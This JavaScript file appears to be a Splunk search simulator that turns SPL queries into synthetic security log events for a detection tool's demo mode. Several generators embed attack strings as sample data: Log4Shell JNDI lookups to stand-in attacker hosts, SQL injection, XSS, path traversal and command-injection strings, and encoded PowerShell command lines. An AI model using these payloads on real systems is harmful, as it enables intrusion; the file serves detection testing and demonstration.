'use strict';

/**
 * Splunk Simulator
 *
 * Parses the SPL query intent and returns realistic synthetic log events.
 * Used when SPLUNK_TOKEN is not configured or demo mode is active.
 *
 * Supports patterns for:
 *  - Failed login / auth events
 *  - Brute force / account lockout
 *  - Privileged account usage
 *  - Lateral movement (SMB, WMI, PsExec)
 *  - Suspicious outbound / data exfil
 *  - Malware / endpoint (sysmon)
 *  - Port scan / recon
 *  - DNS tunnelling
 *  - Web attacks (SQLi, Log4Shell)
 *  - After-hours access
 *  - Generic stats/timechart fallback
 */

const { v4: uuidv4 } = require('uuid');

// ── Data pools ────────────────────────────────────────────────────────────────

const USERS = [
  'admin', 'jsmith', 'adevade', 'mwilson', 'krogers',
  'svc_backup', 'svc_deploy', 'dbadmin', 'root', 'guest',
];

const INTERNAL_IPS = [
  '10.0.0.12', '10.0.1.45', '10.0.2.88', '192.168.1.100',
  '192.168.1.200', '10.10.5.33', '10.10.5.67',
];

const EXTERNAL_IPS = [
  '185.220.101.47', '91.108.4.200', '103.21.244.0',
  '198.51.100.22', '203.0.113.5', '45.142.212.100',
  '194.165.16.11', '5.188.86.172',
];

const HOSTS = [
  'DC01', 'WKSTN-14', 'WKSTN-22', 'FILESERVER01',
  'MAIL01', 'WEB01', 'DB01', 'JUMP01',
];

const PROCESSES = [
  'powershell.exe', 'cmd.exe', 'wscript.exe', 'mshta.exe',
  'rundll32.exe', 'regsvr32.exe', 'schtasks.exe', 'net.exe',
  'mimikatz.exe', 'psexec.exe', 'certutil.exe', 'bitsadmin.exe',
];

const AUTH_METHODS = ['NTLM', 'Kerberos', 'LDAP', 'RADIUS', 'OAuth'];
const SEVERITY = ['low', 'medium', 'high', 'critical'];

function rand(arr) { return arr[Math.floor(Math.random() * arr.length)]; }
function randInt(min, max) { return Math.floor(Math.random() * (max - min + 1)) + min; }
function randFloat(min, max) { return +(Math.random() * (max - min) + min).toFixed(2); }

function timestamp(minsAgo = 0) {
  const d = new Date(Date.now() - minsAgo * 60 * 1000 - randInt(0, 59) * 1000);
  return d.toISOString().replace('T', ' ').replace(/\.\d+Z$/, ' UTC');
}

function makeJobId() {
  return `scheduler__admin__search_${Date.now()}_${randInt(10000, 99999)}`;
}

// ── Query intent parser ───────────────────────────────────────────────────────

function detectIntent(spl) {
  const s = spl.toLowerCase();

  if (/fail(ed|ure)|action=failure|eventcode=4625/.test(s))      return 'failed_logins';
  if (/brute.?force|count.*>\s*\d|lock/.test(s))                  return 'brute_force';
  if (/success.*after.*fail|credential.stuff/.test(s))            return 'cred_stuffing';
  if (/sudo|privilege|escalat|su -/.test(s))                      return 'privesc';
  if (/admin|root|administrator/.test(s) && /user/i.test(s))      return 'admin_usage';
  if (/smb|port.*445|lateral/.test(s))                            return 'lateral_smb';
  if (/psexec|wmi|remote.exec/.test(s))                           return 'lateral_exec';
  if (/powershell.*enc|encoded.command|obfuscat/.test(s))         return 'powershell_obf';
  if (/sysmon|eventcode=1|process.*creat/.test(s))                return 'process_create';
  if (/dns.*tunnel|qlen|query.*len/.test(s))                      return 'dns_tunnel';
  if (/port.?scan|dc\(dest_port\)|unique_ports/.test(s))          return 'port_scan';
  if (/exfil|bytes_out|large.*transfer|data.loss/.test(s))        return 'exfil';
  if (/after.hour|hour<|hour>/.test(s))                           return 'after_hours';
  if (/log4|jndi|ldap.*\$\{/.test(s))                            return 'log4shell';
  if (/web|uri|http|access_combined/.test(s))                     return 'web_attack';
  if (/timechart|chart/.test(s))                                  return 'timechart';
  if (/stats.*count|stats.*sum/.test(s))                          return 'stats';
  return 'generic';
}

// ── Event generators ──────────────────────────────────────────────────────────

function genFailedLogins(n = 37) {
  const attackerIp = rand(EXTERNAL_IPS);
  const targetUser = rand(['admin', 'jsmith', 'dbadmin', 'krogers']);
  const events = [];
  for (let i = 0; i < n; i++) {
    events.push({
      _time:       timestamp(randInt(0, 120)),
      index:       'security',
      sourcetype:  'WinEventLog:Security',
      EventCode:   '4625',
      action:      'failure',
      user:        i < n * 0.7 ? targetUser : rand(USERS),
      src_ip:      i < n * 0.8 ? attackerIp : rand(EXTERNAL_IPS),
      dest_host:   rand(HOSTS),
      auth_method: rand(AUTH_METHODS),
      failure_reason: rand(['Unknown user name or bad password', 'Account locked out', 'Account disabled']),
      _raw: `EventCode=4625 Account="${targetUser}" Source="${attackerIp}" Failure="Bad password"`,
    });
  }
  return { events, count: events.length, summary: `${n} failed login events found` };
}

function genBruteForce() {
  const src = rand(EXTERNAL_IPS);
  const targets = USERS.slice(0, 4);
  const events = [];
  targets.forEach(user => {
    const cnt = randInt(12, 60);
    events.push({
      _time:       timestamp(randInt(0, 30)),
      user,
      src_ip:      src,
      count:       cnt,
      bucket_time: timestamp(randInt(0, 5)),
      _raw: `user="${user}" src_ip="${src}" failure_count=${cnt} (5-minute window)`,
    });
  });
  return { events, count: events.length, summary: `${events.length} users targeted — brute force pattern detected` };
}

function genPrivesc() {
  const events = [];
  for (let i = 0; i < randInt(5, 15); i++) {
    const user = rand(USERS.slice(1, 5));
    events.push({
      _time:      timestamp(randInt(0, 240)),
      index:      'security',
      sourcetype: 'syslog',
      user,
      host:       rand(HOSTS),
      command:    rand(['sudo su -', 'sudo bash', 'sudo -i', '/usr/bin/su root']),
      count:      randInt(1, 8),
      _raw: `user="${user}" command="sudo su -" host="${rand(HOSTS)}"`,
    });
  }
  return { events, count: events.length, summary: `${events.length} privilege escalation events` };
}

function genAdminUsage() {
  const events = [];
  const adminUsers = ['admin', 'root', 'Administrator', 'dbadmin'];
  adminUsers.forEach(user => {
    const actions = ['login', 'file_read', 'config_change', 'user_create', 'service_start'];
    actions.forEach(action => {
      if (Math.random() > 0.4) {
        events.push({
          _time:      timestamp(randInt(0, 480)),
          user,
          action,
          host:       rand(HOSTS),
          count:      randInt(1, 25),
          _raw: `user="${user}" action="${action}" host="${rand(HOSTS)}"`,
        });
      }
    });
  });
  return { events, count: events.length, summary: `${events.length} privileged account actions` };
}

function genLateralSmb() {
  const attacker = rand(INTERNAL_IPS);
  const targets = INTERNAL_IPS.filter(ip => ip !== attacker).slice(0, randInt(4, 7));
  const events = targets.map(dest => ({
    _time:      timestamp(randInt(0, 60)),
    src_ip:     attacker,
    dest_ip:    dest,
    dest_port:  445,
    unique_targets: targets.length,
    protocol:   'SMB',
    _raw: `src="${attacker}" dest="${dest}" dest_port=445 protocol=SMB`,
  }));
  return { events, count: events.length, summary: `${attacker} connected to ${targets.length} SMB targets — lateral movement suspected` };
}

function genPowershellObf() {
  const samples = [
    'powershell.exe -NoP -W Hidden -Enc JABjAGwAaQBlAG4AdAA=',
    'powershell -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA...',
    'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -enc UwB0AGEAcgB0',
  ];
  const events = samples.map((cmd, i) => ({
    _time:        timestamp(randInt(0, 30)),
    host:         rand(HOSTS),
    user:         rand(USERS),
    Image:        'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
    ParentImage:  rand(['cmd.exe', 'explorer.exe', 'svchost.exe', 'wscript.exe']),
    CommandLine:  cmd,
    EventCode:    1,
    _raw: `EventCode=1 Image="powershell.exe" CommandLine="${cmd}"`,
  }));
  return { events, count: events.length, summary: `${events.length} obfuscated PowerShell executions detected` };
}

function genProcessCreate() {
  const suspiciousProcs = PROCESSES.slice(0, 6);
  const events = [];
  suspiciousProcs.forEach(proc => {
    if (Math.random() > 0.3) {
      events.push({
        _time:       timestamp(randInt(0, 120)),
        host:        rand(HOSTS),
        user:        rand(USERS),
        Image:       proc,
        ParentImage: rand(['explorer.exe', 'cmd.exe', 'svchost.exe']),
        count:       randInt(1, 4),
        EventCode:   1,
        _raw: `EventCode=1 Image="${proc}" User="${rand(USERS)}"`,
      });
    }
  });
  return { events, count: events.length, summary: `${events.length} suspicious process creation events` };
}

function genDnsTunnel() {
  const src = rand(INTERNAL_IPS);
  const events = [];
  const domains = [
    'aabbccddee112233445566778899.evil.com',
    'data-chunk-0001.exfil.attacker.net',
    'c2-beacon-xyz-longsubdomain.malware.io',
  ];
  domains.forEach(domain => {
    events.push({
      _time:       timestamp(randInt(0, 20)),
      src_ip:      src,
      query:       domain,
      qlen:        domain.length,
      avg_qlen:    randFloat(45, 80),
      count:       randInt(50, 400),
      _raw: `src="${src}" query="${domain}" len=${domain.length}`,
    });
  });
  return { events, count: events.length, summary: `DNS tunnelling suspected from ${src} — anomalous query lengths` };
}

function genPortScan() {
  const src = rand(EXTERNAL_IPS);
  const events = [{
    _time:        timestamp(randInt(0, 15)),
    src_ip:       src,
    unique_ports: randInt(120, 500),
    top_ports:    [22, 80, 443, 3389, 445, 8080, 8443, 3306, 5432],
    _raw: `src="${src}" unique_dest_ports=${randInt(120, 500)}`,
  }];
  return { events, count: events.length, summary: `Port scan from ${src} — ${events[0].unique_ports} unique ports probed` };
}

function genExfil() {
  const src = rand(INTERNAL_IPS);
  const dest = rand(EXTERNAL_IPS);
  const bytes = randInt(1, 5) * 1073741824; // 1-5 GB
  const events = [{
    _time:       timestamp(randInt(0, 60)),
    src_ip:      src,
    dest_ip:     dest,
    total_bytes: bytes,
    total_gb:    (bytes / 1073741824).toFixed(2),
    protocol:    'HTTPS',
    _raw: `src="${src}" dest="${dest}" bytes_out=${bytes} protocol=HTTPS`,
  }];
  return { events, count: events.length, summary: `${events[0].total_gb} GB sent from ${src} to external ${dest}` };
}

function genAfterHours() {
  const events = [];
  for (let i = 0; i < randInt(8, 18); i++) {
    const hour = randInt(0, 5);
    events.push({
      _time:      timestamp(randInt(0, 2880)),
      user:       rand(USERS),
      src_ip:     rand([...EXTERNAL_IPS, ...INTERNAL_IPS]),
      hour,
      action:     'success',
      count:      randInt(1, 15),
      _raw: `user="${rand(USERS)}" hour=${hour} action=success`,
    });
  }
  return { events, count: events.length, summary: `${events.length} successful logins during off-hours (midnight–6am)` };
}

function genLog4Shell() {
  const src = rand(EXTERNAL_IPS);
  const payloads = [
    '${jndi:ldap://attacker.com/exploit}',
    '${${lower:j}ndi:ldap://185.220.101.47/a}',
    '${jndi:rmi://103.21.244.0:1099/evil}',
  ];
  const events = payloads.map(payload => ({
    _time:       timestamp(randInt(0, 30)),
    src_ip:      src,
    uri_query:   payload,
    status:      rand([200, 400, 500]),
    method:      'GET',
    _raw: `src="${src}" uri_query="${payload}" status=${rand([200, 400, 500])}`,
  }));
  return { events, count: events.length, summary: `Log4Shell exploitation attempts from ${src}` };
}

function genWebAttack() {
  const events = [];
  const payloads = [
    "' OR 1=1 --", "UNION SELECT * FROM users", "<script>alert(1)</script>",
    '../../../etc/passwd', 'cmd.exe /c whoami',
  ];
  payloads.forEach(payload => {
    events.push({
      _time:      timestamp(randInt(0, 60)),
      src_ip:     rand(EXTERNAL_IPS),
      uri:        `/api/search?q=${encodeURIComponent(payload)}`,
      status:     rand([200, 400, 403, 500]),
      method:     rand(['GET', 'POST']),
      payload,
      _raw: `src="${rand(EXTERNAL_IPS)}" uri="${payload}" status=400`,
    });
  });
  return { events, count: events.length, summary: `${events.length} web attack payloads detected` };
}

function genTimechart() {
  const events = [];
  for (let i = 23; i >= 0; i--) {
    events.push({
      _time:  timestamp(i * 60),
      count:  randInt(0, 50),
      _span:  '1h',
      _raw:   `time_bucket hour=${i} count=${randInt(0, 50)}`,
    });
  }
  return { events, count: events.length, summary: `24-hour timechart with ${events.reduce((s, e) => s + e.count, 0)} total events` };
}

function genStats() {
  const rows = USERS.slice(0, 5).map(user => ({
    user,
    count:     randInt(1, 200),
    src_ip:    rand(INTERNAL_IPS),
    _raw: `user="${user}" count=${randInt(1, 200)}`,
  }));
  return { events: rows, count: rows.length, summary: `Stats aggregation — ${rows.length} result rows` };
}

function genGeneric() {
  const events = [];
  for (let i = 0; i < randInt(5, 20); i++) {
    events.push({
      _time:      timestamp(randInt(0, 120)),
      host:       rand(HOSTS),
      user:       rand(USERS),
      action:     rand(['login', 'logout', 'file_access', 'config_change']),
      severity:   rand(SEVERITY),
      _raw: `host="${rand(HOSTS)}" user="${rand(USERS)}" event_id=${randInt(4000, 5000)}`,
    });
  }
  return { events, count: events.length, summary: `${events.length} security events returned` };
}

// ── Dispatch table ────────────────────────────────────────────────────────────

const GENERATORS = {
  failed_logins:  genFailedLogins,
  brute_force:    genBruteForce,
  cred_stuffing:  () => { const r = genBruteForce(); r.summary = 'Credential stuffing: multiple failures followed by success'; return r; },
  privesc:        genPrivesc,
  admin_usage:    genAdminUsage,
  lateral_smb:    genLateralSmb,
  lateral_exec:   genLateralSmb,
  powershell_obf: genPowershellObf,
  process_create: genProcessCreate,
  dns_tunnel:     genDnsTunnel,
  port_scan:      genPortScan,
  exfil:          genExfil,
  after_hours:    genAfterHours,
  log4shell:      genLog4Shell,
  web_attack:     genWebAttack,
  timechart:      genTimechart,
  stats:          genStats,
  generic:        genGeneric,
};

// ── Public API ────────────────────────────────────────────────────────────────

/**
 * Simulates a Splunk search job lifecycle.
 * @param {string} spl  Validated SPL query
 * @returns {Promise<{ jobId, mode, count, events, summary, durationMs }>}
 */
async function search(spl) {
  const start  = Date.now();
  const intent = detectIntent(spl);
  const gen    = GENERATORS[intent] || genGeneric;
  const result = gen();

  // Simulate realistic network latency
  const delay = randInt(400, 1400);
  await new Promise(r => setTimeout(r, delay));

  return {
    jobId:      makeJobId(),
    mode:       'simulator',
    intent,
    count:      result.count,
    events:     result.events,
    summary:    result.summary,
    durationMs: Date.now() - start,
  };
}

module.exports = { search, detectIntent };
